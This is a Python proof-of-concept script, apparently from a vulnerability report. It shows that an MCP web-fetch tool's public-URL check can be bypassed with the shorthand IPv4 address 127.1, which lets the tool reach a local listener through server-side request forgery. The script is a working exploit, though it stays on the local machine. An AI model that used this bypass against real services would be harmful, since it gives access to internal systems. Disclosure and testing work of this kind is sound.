#!/usr/bin/env python3
"""D3-017: webfetch SSRF check bypass via non-canonical IPv4 (127.1).

Run:
    pip install webfetch-llm==0.1.3
    python poc.py
"""
import os
import shutil
import sys
import tempfile
import threading
import time
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from mcp_client import Client  # noqa: E402

hits = []


class Handler(BaseHTTPRequestHandler):
    def do_GET(self):
        hits.append(self.path)
        body = b"<html><body>poc</body></html>"
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers()
        self.wfile.write(body)

    def log_message(self, *a):
        pass


srv = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
port = srv.server_address[1]
threading.Thread(target=srv.serve_forever, daemon=True).start()
print(f"[1/3] local listener on 127.0.0.1:{port}")

exe = Path(sys.executable).with_name("webfetch-mcp")
cmd = [str(exe) if exe.exists() else (shutil.which("webfetch-mcp") or "webfetch-mcp")]
work = tempfile.mkdtemp(prefix="d3-017-")

print("[2/3] starting webfetch and calling fetch_url with 127.1")
with Client(cmd, cwd=work) as cli:
    print("tools:", ", ".join(t["name"] for t in cli.list_tools()))
    res = cli.call("fetch_url", {"url": f"http://127.1:{port}/x"}, timeout=60)
    print("tool response:", str(res)[:400])

time.sleep(1)
print("[3/3] checking the listener")
print("hits:", hits)
if not any(h.startswith("/x") for h in hits):
    raise SystemExit("FAIL: no request reached 127.0.0.1 through the 127.1 form")
print("PASS: non-canonical IPv4 127.1 passed the public-URL check and reached loopback")

